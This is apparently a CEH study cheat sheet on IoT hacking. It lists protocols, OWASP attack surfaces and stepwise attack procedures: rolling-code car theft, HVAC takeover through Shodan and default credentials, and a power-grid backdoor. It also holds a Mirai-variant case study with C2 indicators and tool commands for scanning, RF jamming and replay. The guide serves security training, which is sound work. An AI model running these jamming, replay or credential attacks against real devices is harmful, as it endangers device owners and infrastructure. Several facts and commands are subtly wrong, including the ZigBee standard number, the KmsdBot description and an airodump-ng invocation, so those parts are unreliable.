# CEH Module 18 — IoT and OT Hacking: Detailed Methodology Cheat Sheet

Source: Module 18_ IoT and OT Hacking.pdf
Module: IoT and OT Hacking (Module 18 of CEH v12/AI-enhanced edition)

---

## PART 1: IoT (INTERNET OF THINGS)

---

## 1. IOT CONCEPTS

### 1.1 What is IoT?
The Internet of Things (IoT), also known as the Internet of Everything (IoE), refers to computing devices that are web-enabled and capable of sensing, collecting, and sending data using sensors, communication hardware, and embedded processors. A "thing" is a device implanted in a natural, human-made, or machine-made object with network communication capability.

### 1.2 How the IoT Works (4 Primary Systems)
1. **IoT Devices** — sensing and data collection endpoints
2. **Gateway Systems** — bridge between IoT device (internal network) and end-user (external network); performs message routing, identification, subscribing
3. **Cloud Server / Data Storage** — stores collected data, performs data analysis, transmits processed data to user
4. **Remote Control using Mobile App** — end-user monitors/controls IoT devices remotely via mobile app

### 1.3 IoT Architecture Layers

| Layer | Description |
|-------|-------------|
| **Edge Technology Layer** | Hardware components: sensors, RFID tags, readers, soft sensors, the device itself; data collection and device connection |
| **Access Gateway Layer** | Bridges two endpoints (device and client); initial data handling; message routing, identification, subscribing |
| **Internet Layer** | Communication between endpoints (device-to-device, device-to-cloud, device-to-gateway, back-end data sharing) |
| **Middleware Layer** | Interface between application and hardware layers; data management, device management, data analysis, aggregation, filtering, device discovery, access control |
| **Application Layer** | Top of stack; delivery of services to users (building, industrial, manufacturing, automobile, security, healthcare) |

### 1.4 IoT Communication Models

| Model | Description | Protocols |
|-------|-------------|-----------|
| **Device-to-Device** | Inter-connected devices interact through the Internet; predominantly ZigBee, Z-Wave, Bluetooth | ZigBee, Z-Wave, Bluetooth |
| **Device-to-Cloud** | Devices communicate with cloud directly (not directly with client); uses Wi-Fi or Ethernet, sometimes Cellular | Wi-Fi, Ethernet, Cellular |
| **Device-to-Gateway** | IoT device communicates with intermediate gateway, which communicates with cloud; gateway provides security features and protocol translation | ZigBee, Z-Wave |
| **Back-End Data-Sharing** | Extends device-to-cloud; data uploaded to cloud accessed by authorized third parties | Cloud APIs |

### 1.5 IoT Technologies and Protocols

**Short-Range Wireless:**
- **Bluetooth Low Energy (BLE)** — wireless personal area network; healthcare, security, entertainment, fitness
- **Light-Fidelity (Li-Fi)** — Visible Light Communications (VLC) using household light bulbs; up to 224 Gbps
- **Near-Field Communication (NFC)** — magnetic field induction; contactless payment, social networking, document identification
- **QR Codes and Barcodes** — machine-readable tags; QR = 2D, barcode = 1D/2D
- **Radio-Frequency Identification (RFID)** — stores data in tags read using electromagnetic fields
- **Thread** — IPv6-based networking protocol for IoT home automation
- **Wi-Fi** — 802.11n, up to 600 Mbps, ~50 m range
- **Wi-Fi Direct** — peer-to-peer communication without AP
- **Z-Wave** — low-power, short-range home automation (HVAC, thermostats, garages, home cinemas)
- **Zig-Bee** — IEEE 203.15.4; low data rate, restricted area, 10–100 m range
- **ANT** — Adaptive Network Topology; multicast wireless sensor network; sports and fitness sensors

**Medium-Range Wireless:**
- **HaLow** — Wi-Fi variant, extended range, rural areas, low data rate
- **LTE-Advanced** — enhancement to LTE, higher capacity and range
- **6LoWPAN** — IPv6 over Low-Power Wireless Personal Area Networks; small low-power devices
- **QUIC** — Quick UDP Internet Connections; multiplexed connections over UDP, SSL/TLS-equivalent security

**Long-Range Wireless:**
- **LPWAN** — Low Power Wide Area Networking; long-range communications
  - **LoRaWAN** — mobile, industrial M2M, secure two-way communications, smart cities, healthcare
  - **Sigfox** — short battery life, limited data transfer
  - **Neul** — TV white space spectrum, high-quality, high-power, high-coverage, low-cost
- **VSAT** — Very Small Aperture Terminal; small dish antennas, broadband/narrowband data
- **Cellular** — longer distance, high-quality data, expensive, high power consumption
- **MQTT** — Message Queuing Telemetry Transport; ISO standard lightweight protocol; remote locations via satellite
- **NB-IoT** — Narrowband IoT; variant of LoRaWAN/Sigfox, enhanced PHY, M2M communication

**Wired Communication:**
- **Ethernet** — wired LAN
- **MoCA** — Multimedia over Coax Alliance; HD video over coaxial cables
- **PLC** — Power-Line Communication; electrical wires transmit power and data; home automation, industrial devices, BPL

### 1.6 IoT Operating Systems

| OS | Description |
|----|-------------|
| Windows 10 IoT | Microsoft family of OS for embedded systems |
| Amazon FreeRTOS | Free open-source OS for IoT microcontrollers; low-power edge devices |
| Fuchsia | Google open-source OS for embedded systems, smartphones, tablets |
| RIOT | Few resource requirements, energy efficient; embedded systems, actuator boards, sensors |
| Ubuntu Core (Snappy) | Robots, drones, edge gateways |
| ARM Mbed OS | Low-powered devices such as wearables |
| Zephyr | Low-power, resource-constrained devices |
| Embedded Linux | Small, medium, large embedded systems |
| NuttX RTOS | 8-bit and 32-bit microcontrollers |
| Integrity RTOS | Aerospace, defense, industrial, automotive, medical |
| Apache Mynewt | BLE protocol devices |
| Tizen | Linux-based OS for smartphones, tablets, smart TVs, wearables, IoT |

### 1.7 IoT Application Protocols
- **CoAP** — Constrained Application Protocol; web transfer for constrained nodes; M2M, building automation, smart energy
- **Edge** — Edge computing; moves computational processing to network edge
- **LWM2M** — Lightweight Machine-to-Machine; application-layer communication; IoT device management
- **Physical Web** — enables interaction with nearby IoT devices; reveals URLs broadcast by BLE beacons
- **XMPP** — eXtensible Messaging and Presence Protocol; real-time communication
- **Mihini/M3DA** — communication between M2M server and embedded gateway applications

### 1.8 IoT Challenges
- Lack of Security and Privacy
- Vulnerable Web Interfaces
- Legal, Regulatory, and Rights Issues
- Default, Weak, and Hardcoded Credentials
- Clear Text Protocols and Unnecessary Open Ports
- Coding Errors (Buffer Overflow)
- Storage Issues
- Difficult-to-Update Firmware and OS
- Interoperability Standard Issues
- Physical Theft and Tampering
- Lack of Vendor Support for Fixing Vulnerabilities
- Emerging Economy and Development Issues
- Handling of Unstructured Data
- Scalability
- Power Consumption
- Regulatory Compliance
- Integration with Legacy Systems

### 1.9 OWASP Top 10 IoT Threats (2018)
1. Weak, Guessable, or Hardcoded Passwords
2. Insecure Network Services
3. Insecure Ecosystem Interfaces
4. Lack of Secure Update Mechanisms
5. Use of Insecure or Outdated Components
6. Insufficient Privacy Protection
7. Insecure Data Transfer and Storage
8. Lack of Device Management
9. Insecure Default Settings
10. Lack of Physical Hardening

---

## 2. OWASP IOT ATTACK SURFACE AREAS

| Attack Surface Area | Key Vulnerabilities |
|---------------------|---------------------|
| **1. Ecosystem (General)** | Interoperability standards, data governance, system-wide failure, individual stakeholder risks, implicit trust, enrollment security, decommissioning, lost access procedures |
| **2. Device Memory** | Sensitive data (cleartext usernames/passwords, third-party credentials, encryption keys), firmware extraction, User CLI, Admin CLI, privilege escalation, reset to insecure state |
| **3. Device Physical Interfaces** | Removal of storage media, tamper resistance, debug port (UART/Serial, JTAG/SWD), device ID/serial number exposure |
| **4. Device Web Interface** | OWASP Web Top 10, OWASP ASVS, OWASP Testing Guide; credential management (username enumeration, weak passwords, account lockout, default credentials, insecure password recovery); sensitive data exposure (backdoor accounts, hardcoded credentials, encryption keys) |
| **5. Device Firmware** | Firmware version display, vulnerable services (web, SSH, TFTP), Heartbleed/Shellshock/old PHP, security-related function API exposure, firmware downgrade possibility |
| **6. Device Network Services** | Information disclosure, User/Admin CLI, injection, DoS, unencrypted services, poorly implemented encryption, test/development services, buffer overflow, UPnP, vulnerable UDP services; firmware OTA update block, insecure channel loading, replay attack, lack of payload verification/integrity check |
| **7. Administrative Interface** | Information disclosure, injection, DoS, unencrypted services, buffer overflow, UPnP, 2FA, insecure direct object references, inability to wipe device |
| **8. Local Data Storage** | Unencrypted data, data encrypted with discovered keys, lack of data integrity checks, static same encryption/decryption key |
| **9. Cloud Web Interface** | Standard web vulns, credential management, transport encryption, 2FA, unencrypted/encrypted PII sent |
| **10. Third-party Backend APIs** | Device/location leaked, update sent without encryption, updates not signed, update location writable, update verification |
| **11. Update Mechanism** | Update authentication, malicious update, missing update mechanism, no manual update mechanism |
| **12. Mobile Application** | Implicit trust of cloud/mobile app, weak authentication, weak passwords, insecure data storage, transport encryption, 2FA |
| **13. Vendor Backend APIs** | Inherent trust of cloud/mobile app, weak authentication, weak access controls, injection attacks, hidden services |
| **14. Ecosystem Communication** | Health checks, heartbeats, ecosystem commands, deprovisioning, pushing updates; LAN, LAN to Internet, short range, non-standard, wireless (Wi-Fi, Z-wave, XBee, Zigbee, Bluetooth, LoRa), protocol fuzzing |
| **15. Authentication/Authorization** | Auth values disclosure, reuse of session key/token, device-to-device/mobile/cloud authentication, lack of dynamic authentication |
| **16. Privacy** | User data disclosure, user/device location disclosure, differential privacy |
| **17. Hardware (Sensors)** | Sensing environment manipulation, tampering (physical), damage (physical) |

---

## 3. OWASP IOT VULNERABILITIES

| # | Vulnerability | Attack Surface | Description |
|---|---------------|----------------|-------------|
| 1 | Username Enumeration | Admin Interface, Device Web Interface, Cloud Interface, Mobile App | Ability to collect valid usernames via authentication mechanism |
| 2 | Weak Passwords | Admin Interface, Device Web Interface, Cloud Interface, Mobile App | Set passwords to "1234"/"123456"; pre-programmed default passwords |
| 3 | Account Lockout | Admin Interface, Device Web Interface, Cloud Interface, Mobile App | Continue auth attempts after 3–5 failed logins |
| 4 | Unencrypted Services | Device Network Services | Network services not properly encrypted against eavesdropping/tampering |
| 5 | Two-factor Authentication | Admin Interface, Cloud Web Interface, Mobile App | Lack of 2FA mechanisms (security token, fingerprint scanner) |
| 6 | Poorly Implemented Encryption | Device Network Services | Encryption improperly configured/not updated (e.g., SSL v2) |
| 7 | Update Sent Without Encryption | Update Mechanism | Updates transmitted without TLS/encryption |
| 8 | Update Location Writable | Update Mechanism | Storage location for update files is world-writable |
| 9 | Denial of Service | Device Network Services | Service can be attacked to deny service to device |
| 10 | Removal of Storage Media | Device Physical Interfaces | Ability to physically remove storage media |
| 11 | No Manual Update Mechanism | Update Mechanism | No ability to manually force update check |
| 12 | Missing Update Mechanism | Update Mechanism | No ability to update the device |
| 13 | Firmware Version Display and/or Last Update Date | Device Firmware | Firmware version/date not displayed |
| 14 | Firmware and Storage Extraction | JTAG/SWD, In-Situ Dumping, Intercepting OTA, Download from Manufacturer, eMMC Tapping, Unsoldering SPI Flash/eMMC | Firmware contains source code, binaries, preset passwords, SSH keys |
| 15 | Manipulating the Code Execution Flow | JTAG/SWD Interface, Side-Channel Attacks (Glitching) | Modify firmware execution, bypass software-based security controls; side-channel attacks modify execution flow or leak info |
| 16 | Obtaining Console Access | Serial Interfaces (SPI/UART) | Full console access via serial interface; custom bootloaders can be bypassed |
| 17 | Insecure Third-Party Software Components | — | Out-of-date BusyBox, OpenSSL, SSH, web servers |

---

## 4. IOT THREATS AND ATTACK TECHNIQUES

### 4.1 IoT Attack Types

| Attack | Description |
|--------|-------------|
| **DDoS Attack** | Convert devices into botnet army to target specific system/server, making it unavailable |
| **Attack on HVAC Systems** | Exploit HVAC vulnerabilities to steal credentials and launch further attacks on target network |
| **Rolling Code Attack** | Jam and sniff signal to obtain code transferred to vehicle's receiver; use it to unlock and steal vehicle |
| **BlueBorne Attack** | Connect to nearby devices; exploit Bluetooth protocol vulnerabilities to compromise device |
| **Jamming Attack** | Jam signal between sender and receiver with malicious traffic; endpoints unable to communicate |
| **Remote Access using Backdoor** | Exploit IoT vulnerabilities to turn device into backdoor; gain access to organization's network |
| **Remote Access using Telnet** | Exploit open telnet port to obtain information shared between connected devices (software/hardware models) |
| **Sybil Attack** | Use multiple forged identities to create illusion of traffic congestion; affects communication between neighboring nodes |
| **Exploit Kits** | Malicious script exploits poorly patched vulnerabilities in IoT device |
| **Man-in-the-Middle Attack** | Pretend to be legitimate sender; intercept all communication between sender and receiver; hijack communication |
| **Replay Attack** | Intercept legitimate messages; continuously send intercepted message to target device to perform DoS or crash device |
| **Forged Malicious Device** | Replace authentic IoT devices with malicious devices if physical access to network |
| **Side-Channel Attack** | Extract information about encryption keys by observing emission of signals (side channels) from IoT devices |
| **Ransomware Attack** | Malware uses encryption to block user's access to device (lock screen or files) until ransom paid |
| **Client Impersonation** | Masquerade as legitimate smart device/server using malicious device; compromise IoT client device |
| **SQL Injection Attack** | Exploit vulnerabilities in mobile/web applications used to control IoT devices |
| **SDR-Based Attack** | Use software-based radio communication system to examine communication signals in IoT network; send spam messages |
| **Fault Injection Attack** | Introduce fault behavior in IoT device to exploit faults and compromise device security |
| **Network Pivoting** | Use malicious smart device to connect and gain access to closed server; pivot to other devices/network connections |
| **DNS Rebinding Attack** | Obtain access to victim's router using malicious JavaScript code injected on a web page |
| **Firmware Update (FOTA) Attack** | Intercept and manipulate firmware update process to inject malicious code |

### 4.2 DDoS Attack on IoT — Steps
1. Attacker gains remote access to vulnerable devices
2. After gaining access, injects malware into IoT devices to turn them into botnets
3. Attacker uses command and control center to instruct botnets to send multiple requests to target server
4. Target server goes offline and becomes unavailable

### 4.3 Exploiting HVAC Systems — Steps
1. Attacker uses Shodan (https://www.shodan.io) to search for vulnerable industrial control systems (ICSs)
2. Based on vulnerable ICSs found, searches for default user credentials using online tools (e.g., https://www.defpass.com)
3. Attacker uses default user credentials to attempt to access the ICS
4. After gaining access to ICS, attempts to gain access to HVAC system remotely through the ICS
5. After gaining access to HVAC system, attacker can control temperature or carry out other attacks on local network

### 4.4 Rolling Code Attack — Steps
1. Victim presses car remote button and tries to unlock the car
2. Attacker uses a jammer that jams car's reception of rolling code and simultaneously sniffs the first code
3. Car does not unlock; victim tries again by sending a second code
4. Attacker sniffs the second code
5. On second attempt by victim, attacker forwards the first code, which unlocks the car
6. Recorded second code is used later by attacker to unlock and steal the vehicle
**Tools:** HackRF One, RFCrack

### 4.5 BlueBorne Attack — Steps
1. Attacker discovers active Bluetooth-enabled devices around him/her (even if not in discoverable mode)
2. After locating nearby device, attacker obtains the MAC address of the device
3. Attacker sends continuous probes to target device to determine the OS
4. After identifying OS, attacker exploits vulnerabilities in Bluetooth protocol to gain access
5. Attacker performs remote code execution or MITM attack and takes full control of the device

### 4.6 Jamming Attack
Overwhelming volume of malicious traffic sent; results in DoS to authorized users; obstructs legitimate traffic; endpoints unable to communicate. Attackers use specialized hardware to transmit radio signals randomly at target device frequency.

### 4.7 Hacking Smart Grid/Industrial Devices: Remote Access using Backdoor
1. Attacker gathers basic information about target organization using social engineering techniques
2. After obtaining email IDs, sends phishing emails with malicious attachment (e.g., Word document)
3. Employee opens email and clicks attachment → backdoor automatically installed
4. Using backdoor, attacker gains access to private network
5. Attacker accesses SCADA network controlling the grid
6. Attacker replaces legitimate firmware with malicious firmware
7. Attacker disables power supply by sending malicious commands to substation control systems

### 4.8 SDR-Based Attacks on IoT
**Types:**
- **Replay Attack:** Capture command sequence from connected devices; use URH (Universal Radio Hacker) to segregate command sequence; inject segregated command sequence on same frequency into IoT network
- **Cryptanalysis Attack:** Same as replay attack plus reverse-engineering the protocol to obtain original signal
- **Reconnaissance Attack:** Obtain information from device's specifications; use multimeters to investigate chipset and discover product ID

**Steps for Replay Attack:**
1. Attacker targets specified frequency required to share information between devices
2. After obtaining frequency, captures original data when commands are initiated by connected devices
3. Once original data collected, uses URH to segregate command sequence
4. Attacker injects segregated command sequence on same frequency into IoT network

### 4.9 Identifying and Accessing Local IoT Devices
**Discovering Local IoT Devices — Steps:**
1. Attacker obtains local IP Address (using malicious code)
2. Attacker requests all available devices in the network
3. Active devices respond with reset packet; inactive devices return timeout
4. Attacker detects all available devices based on responses

**Accessing Local IoT Devices using DNS Rebinding — Steps:**
1. Attacker visits malicious page with malicious JavaScript code
2. JavaScript code begins process; gains access over victim's router
3. Attacker uses DNS rebinding tools such as Singularity of Origin
4. Once DNS rebinding implemented, attacker can command and control local IoT devices
5. Attacker extracts private information (UIDs and BSSIDs of local access points) useful for geo-location

### 4.10 Fault Injection Attacks

| Type | Description |
|------|-------------|
| Optical, EMFI, BBI | Inject faults by projecting lasers and electromagnetic pulses; used in analog blocks (RNGs); high-voltage pulses |
| Power/Clock/Reset Glitching | Faults/glitches injected into power supply for remote execution; skipping key instructions; faults in clock network |
| Frequency/Voltage Tampering | Tamper with operating conditions of chip; modify power supply level and alter clock frequency |
| Temperature Attacks | Alter temperature for operating chip; change operating environment; non-nominal conditions |

---

## 5. IOT ATTACKS IN DIFFERENT SECTORS

| Sector | Attack Type | Consequence |
|--------|-------------|-------------|
| Buildings | Access Control, MITM, DoS, Eavesdropping, Control Hijacking, Reverse Engineering, Rube Goldberg | Loss of confidentiality/availability, privacy |
| Energy/Industrial | Access Control, Reconnaissance, DoS, Eavesdropping, Rube Goldberg, Spear Phishing, Bluebugging | Loss of confidentiality/availability, privacy |
| Consumer and Home | Access Control, MITM, Skill Squatting, Formjacking | Loss of confidentiality/availability, privacy |
| Healthcare and Life Science | Signal-Jamming, Access Control, DoS, Eavesdropping, Sinkhole, Sybil, Bluesnarfing, ZED Sabotage, MITM, Impersonation, GPS Spoofing | Loss of confidentiality/availability, privacy |
| Transportation/Automobile/Security/Public Safety | Eavesdropping, Access Control, Wormhole, Black Hole, Bluesnarfing, ZED Sabotage, Brute Force, DoS | Loss of confidentiality/availability, privacy |
| IT and Networks | Access Control, Ohigashi–Morii (WPA-TKIP), SSL Stripping, Jamming, Fragmentation, Exploitation of Misconfiguration | Loss of confidentiality/availability, privacy |
| Critical Water Infrastructure | Fragmentation, DoS, Exploitation of Misconfiguration | Loss of confidentiality/availability, privacy |
| Agriculture | Path-Based DoS, Reprogram, GPS Spoofing, Signal-Jamming | Loss of confidentiality/availability, privacy |
| Marine | Access Control, Redirecting Communication | Loss of confidentiality/availability, privacy |

---

## 6. IOT MALWARE

| Malware | Source | Description |
|---------|--------|-------------|
| **KmsdBot** | https://www.akamai.com | Android banking Trojan masquerading as Chrome browser; distributed via phishing emails/spam; requests call/SMS permissions; tricks user with fake cash prize |
| **WailingCrab** | — | IoT malware |
| **P2PInfect** | — | IoT malware |
| **NKAbuse** | — | IoT malware |
| **IoTroop** | — | IoT malware |
| **XorDdos** | — | IoT malware |

### 6.1 IZ1H9 Case Study (Mirai-based botnet)
**Step 1: Pre-exploitation** — Identify targets running Linux; search for weakly configured devices; exploit vulnerabilities:
- Tenda G103 command injection
- LB-Link command injection
- DCN DCBI-Netlog-LAB remote code execution
- Zyxel remote code execution

**Step 2: Exploitation** — Download and execute shellscript downloader (lb.sh) from IP 163.123.143[.]126; deletes logs; downloads bot clients for different Linux architectures (dark.x86, dark.mips, dark.mpsl, dark.arm4-7, dark.ppc, dark.m68k, dark.sh4, dark.86_64). Contacts C2 domain dotheneedfull[.]club (212.192.241.72). Spreads through HTTP, SSH, Telnet channels. SSH/Telnet: brute-force using ~100 weak username/password combinations. HTTP: four RCE vulnerabilities to execute shellcode scripts.

**Step 3: Persistence** — Botnet clients establish persistent connections with hardcoded C2 networks. Attack commands:

| Command | Attack Method | Description |
|---------|---------------|-------------|
| 0 | attack_method_tcpsyn | TCP SYN flooding attack |
| 1 | attack_method_tcpack | TCP ACK flooding attack |
| 2 | attack_method_tcpusyn | TCP URG-SYN flooding attack |
| 3 | attack_method_tcpall | TCP DDoS with all options set |
| 4 | attack_method_tcpfrag | TCP fragmentation attack |
| 5 | attack_method_asyn | TCP SYN-ACK flooding attack |
| 6 | attack_method_udpgame | UDP attack targets online gaming servers |
| 7 | attack_method_udpplain | UDP flooding with fewer options |
| 8 | attack_method_greip | GRE IP flooding attack |
| 9 | attack_method_std | STD flooding attack |
| 10 | attack_method_udpdns | DNS flooding attack |
| 11 | attack_method_udpgeneric | UDP flooding attack |
| 12 | attack_app_http | HTTP flooding attack |
| 13 | attack_method_dnsamp | DNS amplification attack |

---

## 7. IOT HACKING METHODOLOGY

### 7.1 Methodology Phases

| Phase | Description |
|-------|-------------|
| **1. Information Gathering** | Extract IP address, protocols (Zigbee, BLE, 5G, IPv6LoWPAN), open ports, device type, geo-location, manufacturing number/company; identify hardware design, infrastructure, main components |
| **2. Vulnerability Scanning** | Search for attack surfaces; identify vulnerabilities in firmware, infrastructure, system components |
| **3. Launch Attacks** | Launch DDoS, rolling-code, signal-jamming, Sybil, MITM, data/identity theft attacks |
| **4. Gain Remote Access** | Remotely gain access and command control while evading detection |
| **5. Maintain Access** | Clear logs, update firmware, use backdoors/trojans to maintain access |

---

## 8. INFORMATION GATHERING TECHNIQUES

### 8.1 Using Shodan
Shodan is a search engine providing information about all Internet-connected devices (routers, traffic lights, CCTV cameras, servers, smart home devices, industrial devices). Gathers IP address, hostname, ISP, device location, banner.

**Shodan Filters:**
```
webcamxp country:US           # Webcams in US
webcamxp city:paris           # Webcams in Paris
webcamxp geo:-50.81,201.80    # Webcam at specific geolocation
net: [IP/CIDR]                # Search based on IP address or CIDR
os: [OS]                      # Search based on operating system
port: [port]                  # Find all open ports
before/after: [date]          # Results within timeframe
port:502                      # ICS/SCADA systems with Modbus port 502
```

### 8.2 Using Censys
Source: https://censys.io — Public search engine backed by ongoing Internet-wide scans; supports full-text searches on protocol banners; identifies vulnerable devices and networks; ZMap and ZGrab scans of IPv4 address space.

### 8.3 Using FOFA
Source: https://en.fofa.info — Cyberspace mapping platform; gather IoT data from any location across global Internet; survey external attack surface assets.

### 8.4 Using MultiPing
Source: https://www.multiping.com — Find IP address of IoT devices in target network.
**Steps:**
1. Open MultiPing; select File → Add Address Range
2. Select router's gateway IP from Initial Address to Add
3. Set Number of addresses to "255"; click OK
4. MultiPing cycles through every IP address; tests each that responds to ping
5. Each row is a device; identify target IoT device IP
6. Set ping interval to 1 second to find target faster

### 8.5 Using FCC ID Search
Source: https://www.fcc.gov/oet/ea/fccid — Find device details and certification.
**Steps:**
1. Open device and examine attached label (has FCC ID)
2. FCC ID consists of grantee ID (first 3–5 characters) and product ID (remaining characters)
3. Go to FCC ID search form; enter grantee code and product ID
4. Click search; displays details and summary with frequencies
5. Click Summary link for basic details; click Detail link for cover letter, external/internal photos, test report, user manual

### 8.6 Information Gathering Tools
| Tool | Source | Description |
|------|--------|-------------|
| **Shodan** | https://www.shodan.io | Search engine for Internet-connected devices |
| **Censys** | https://censys.io | Public search engine; Internet-wide scans; ZMap/ZGrab |
| **FOFA** | https://en.fofa.info | Cyberspace mapping platform |
| **MultiPing** | https://www.multiping.com | IP address discovery |
| **FCC ID Search** | https://www.fcc.gov | Device certification details |
| **Wireshark** | https://www.wireshark.org | Packet sniffing for IoT traffic |

### 8.7 Information Gathering through Sniffing
**Steps to sniff wireless traffic of a web camera:**
1. Run Nmap to identify IoT devices using insecure HTTP ports:
   ```
   nmap -p 80,81,8080,8081 [Target IP address range]
   ```
2. Set up wireless card in monitor mode; identify channel used by target router
3. Put wireless card in monitor mode:
   ```
   airmon-ng start wlan0
   ```
4. Run Airodump-ng to scan nearby wireless networks:
   ```
   airodump-ng start wlan0mon
   ```
5. Discover target network; note channel
6. Set wireless card to listen on same channel (e.g., channel 11):
   ```
   airmon-ng start wlan0mon 11
   ```
7. Launch Wireshark; double-click monitor mode interface (wlan0mon); start capturing

### 8.8 Sniffing using Cascoda Packet Sniffer
Source: https://www.cascoda.com — Captures IEEE 802.15.4 traffic (Thread, KNX-IoT, Zigbee); uses Chili2D packet sniffing firmware; decrypts/analyzes with Wireshark.
**Steps:**
1. Download and run Cascoda's Windows tools; set Wireshark to capture traffic
2. Connect Cascoda Packet Sniffer dongle to machine
3. Run sniffer command:
   ```
   sniffer -w [channel_number]
   ```
4. Wireshark captures IoT traffic; filter using display filters

### 8.9 Sniffing Tools
| Tool | Source | Description |
|------|--------|-------------|
| **Suphacap** | https://www.suphammer.net | Z-Wave sniffer; hardware tool; real-time monitoring of Z-Wave networks; works with Fibaro, Homeseer, Tridium Niagara, Z-Way, SmartThings, Vera |
| **IoT Inspector 2** | https://github.com | IoT traffic sniffer |
| **ZBOSS Sniffer** | https://dsr-iot.com | Zigbee sniffer |
| **tcpdump** | https://www.tcpdump.org | Packet analyzer |
| **Ubiqua Protocol Analyzer** | https://www.ubilogix.com | Protocol analyzer |
| **Perytons Protocol Analyzers** | https://www.perytons.com | Protocol analyzers |

---

## 9. VULNERABILITY SCANNING TECHNIQUES

### 9.1 Using IoTSeeker
Source: https://github.com — Discovers IoT devices using default credentials; vulnerable to hijacking attacks; scans for default factory-set credentials; focuses on HTTP/HTTPS services.
```
perl iotScanner.pl [IP address/range of IP's]
```

### 9.2 Using Genzai
Source: https://github.com — IoT security toolkit; detects and scans IoT dashboards (wireless routers, surveillance cameras, HMIs) for default passwords and vulnerabilities based on paths and versions; fingerprints IoT product by analyzing HTTP responses.
```
./genzai [target_host] -save scan.json
```

### 9.3 Using Nmap
```
nmap -n -Pn -sS -pT:0-65535 -v -A -oX [Name][IP]
nmap -n -Pn -sSU -pT:0-65535,U:0-65535 -v -A -oX [Name][IP]     # Complete TCP+UDP scan
nmap -6 -n -Pn -sSU -pT:0-65535,U:0-65535 -v -A -oX [Name][IP]   # IPv6 capabilities
```

### 9.4 Vulnerability Scanning Tools
| Tool | Source | Description |
|------|--------|-------------|
| **beSTORM** | https://www.beyondsecurity.com | Smart fuzzer; detects buffer overflow; automated protocol-based fuzzing; black-box auditing |
| **Metasploit** | https://www.rapid7.com | Exploitation framework |
| **IoTsploit** | https://iotsploit.co | IoT exploitation framework |
| **IoTSeeker** | https://www.rapid7.com | Default credential scanner |
| **IoTVAS** | https://firmalyzer.com | IoT vulnerability assessment |
| **Enterprise IoT Security** | https://www.paloaltonetworks.com | Enterprise IoT security |

### 9.5 Analyzing Spectrum using Gqrx
Source: https://www.gqrx.dk — SDR implemented with GNU Radio and Qt GUI; uses FunCube dongle, Airspy, HackRF, RTL-SDR, USRP devices.
**Steps:**
1. Download and install:
   ```
   git clone https://github.com/gqrx-sdr/gqrx.git gqrx.git
   cd gqrx.git
   mkdir build
   cd build
   cmake ..
   make
   ```
2. Launch Gqrx:
   ```
   gqrx
   ```

### 9.6 Analyzing IoT Traffic using ONEKEY
Source: https://onekey.com — Discover target IoT devices; analyze network traffic; identify vulnerabilities; record and replay information from communicating devices.

### 9.7 Tools to Perform SDR-Based Attacks
| Tool | Source | Description |
|------|--------|-------------|
| **Universal Radio Hacker (URH)** | https://github.com | Investigate unknown wireless protocols; demodulation; automatic reverse engineering of protocol fields; fuzzing; modulation to inject data |
| **BladeRF** | https://www.nuand.com | SDR hardware |
| **TempestSDR** | https://github.com | SDR tool |
| **HackRF One** | https://greatscottgadgets.com | SDR hardware; 1 MHz to 6 GHz |
| **GP-Simulator** | https://gpspatron.com | GPS simulator |
| **Gqrx** | https://gqrx.dk | SDR software |

---

## 10. LAUNCH ATTACKS — IOT

### 10.1 Rolling Code Attack using RFCrack
Source: https://github.com — Tests RF communications between physical devices over sub-GHz frequencies; used with yardsticks to jam, replay, sniff signals.

**RFCrack Attacks:**
| Option | Description |
|--------|-------------|
| `-i -F` | Perform replay attacks |
| `-s –u` | Send saved payloads |
| `-r -F -M` | Perform rolling-code bypass attacks |
| `-j -F` | Perform jamming |
| `-b -v -F` | Scan incrementally through frequencies |
| `-k` | Scan common frequencies |

**Commands:**
```
python RFCrack.py -i                              # Live replay
python RFCrack.py -r -M MOD_2FSK -F 314350000     # Rolling code
python RFCrack.py -r -M MOD_2FSK -F 314350000 -U -100 -L -10  # Adjust RSSI range
python RFCrack.py -j -F 314000000                 # Jamming
python RFCrack.py -k                              # Scan common frequencies
python RFCrack.py -k -f 433000000 314000000 390000000  # Scan with list
python RFCrack.py -b -v 5000000                   # Incremental scan
python RFCrack.py -s -u ./captures/test.cap -F 315000000 -M MOD_ASK_OOK  # Send saved payload
```

### 10.2 Hacking Zigbee Devices with Open Sniffer
Source: https://www.sewio.net — Wireshark-based analyzer for IEEE 802.15.4, Zigbee, 6LoWPAN, Wireless Hart, ISA100.11a networks. Captures 802.15.4 frames; decodes/visualizes in Wireshark. Can emit packets for DoS; replay captured frames for replay attacks; detects energy over channels.

### 10.3 BlueBorne Attack Using HackRF One
Source: https://greatscottgadgets.com — Hardware- and software-defined radio; range 1 MHz to 6 GHz; half-duplex; transmits/receives radio waves; sniffs GSM to Z-wave.

### 10.4 Replay Attack using HackRF One
**Steps:**
1. Record device's signal:
   ```
   hackrf_transfer -r connector.raw -f [device frequency]
   ```
2. Replay signal to target:
   ```
   hackrf_transfer -t connector.raw -f [device frequency]
   ```

### 10.5 SDR-Based Attacks using RTL-SDR and GNU Radio
**RTL-SDR** — USB dongle; captures active radio signals; 500 kHz to 1.75 GHz; receives/decodes GPS signals; analyzes spectrum; listens to DAB/HD radio; sniffs GSM signals; listens to VHF amateur radio; scans trunked radio; scans cordless phones.

**GNU Radio** — Framework for software radio signals; processing units for signals.
**Tools:**
- `uhd_ft` — spectrum analyzer
- `uhd_rx_cfile` — stores wave samples
- `uhd_rx_nogui` — obtain and listen to incoming signals
- `uhd_siggen_gui` — create simple signals (sine, square, noise)
- `gr_plot` — present previously recorded samples

### 10.6 Side-Channel Attack using ChipWhisperer
Source: https://newae.com — Open-source toolchain for embedded hardware security research; side-channel power analysis and glitching attacks; extracts cryptographic keys.

**Components:**
- **Capture Board** — special hardware for capturing small signals with synchronized clock
- **Target Board** — processor programmed for secure operation

**Classes of side-channel attacks:** cache attacks, timing attacks, power-monitoring attacks, electromagnetic attacks, acoustic cryptanalysis, fault analysis, data remanence, optical attacks.

### 10.7 Identifying IoT Communication Buses and Interfaces
Identifies UART, SPI, JTAG, I2C to gain shell access, extract firmware. Tools: BUS Auditor, DIVA, PCB.

**BUS Auditor** — 16 independent channels (CH0 to CH15).

**UART Identification:**
```
run busauditor.generic.uartscan -v 3.3 -p /dev/ttyACM0 -s 0 -e 1
```
-v → voltage, -p → dev/tty* port, -s → starting channel, -e → ending channel

**JTAG Identification:**
```
run busauditor.generic.jtagscan -v 3.3 -p /dev/ttyACM0 -s 0 -e 10
```

**I2C Identification:**
```
run busauditor.generic.i2scan -v 3.3 -p /dev/ttyACM0 -s 0 -e 10
```

